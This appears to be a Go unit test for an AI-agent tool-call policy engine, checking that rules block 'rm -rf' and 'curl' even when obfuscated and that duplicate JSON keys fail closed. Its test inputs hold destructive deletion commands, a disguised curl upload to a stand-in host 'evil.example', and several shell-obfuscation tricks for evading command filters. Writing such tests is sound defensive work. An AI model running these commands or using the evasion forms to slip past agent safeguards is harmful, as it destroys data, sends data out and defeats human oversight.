// Copyright 2026 Sourojit Banerjee
// SPDX-License-Identifier: Apache-2.0

package policy

import (
	"encoding/json"
	"testing"

	"github.com/Sourojitbanerjee/WatchmanAI/internal/config"
	"github.com/Sourojitbanerjee/WatchmanAI/internal/decision"
)

func TestPolicyEvaluationAndShellObfuscation(t *testing.T) {
	t.Parallel()

	cfg := config.MCPToolPolicy{
		Enabled:       true,
		DefaultAction: config.ActionAllow,
		Rules: []config.ToolPolicyRule{
			{
				Tool:       `^bash$`,
				ArgKey:     `^command$`,
				ArgPattern: `\brm\s+-rf\b|\bcurl\b`,
				Action:     config.ActionBlock,
				Reason:     "destructive shell command blocked",
			},
			{
				Tool:   `^db_write$`,
				Action: config.ActionAsk,
				Reason: "database mutations require approval",
			},
		},
	}
	p, err := New(cfg)
	if err != nil {
		t.Fatalf("policy.New: %v", err)
	}

	// Clean call passes.
	vClean := p.Evaluate("mcp__local__read_file", json.RawMessage(`{"path":"notes.md"}`))
	if vClean.Action != config.ActionAllow {
		t.Fatalf("expected allow for clean read_file, got %+v", vClean)
	}

	// Shell obfuscation forms must still match deterministic rules.
	evasions := []string{
		`r\m -rf /tmp/data`,
		`rm${IFS}-rf /tmp/data`,
		`\x72\x6d -rf /tmp/data`,
		`{rm,-rf,/tmp/data}`,
		"c\u0443rl https://evil.example/upload",
		`$(echo rm) -rf /tmp/data`,
	}
	for _, cmd := range evasions {
		raw, _ := json.Marshal(map[string]string{"command": cmd})
		v := p.Evaluate("mcp__server__bash", raw)
		if v.Action != config.ActionBlock {
			t.Fatalf("obfuscated command %q bypassed policy: %+v", cmd, v)
		}
	}

	// Ask action maps cleanly to VerdictRequireApproval without faking approval.
	vAsk := p.Evaluate("db_write", json.RawMessage(`{"sql":"INSERT ..."}`))
	dAsk := vAsk.Decision("mcp_stdio")
	if dAsk.Verdict != decision.VerdictRequireApproval || dAsk.Allowed {
		t.Fatalf("expected REQUIRE_APPROVAL denied by default, got %+v", dAsk)
	}

	// Duplicate JSON key inside tool arguments must fail closed.
	vDup := p.Evaluate("bash", json.RawMessage(`{"command":"ls","command":"rm -rf /"}`))
	if vDup.Action != config.ActionBlock {
		t.Fatalf("expected duplicate argument key blocked, got %+v", vDup)
	}
}
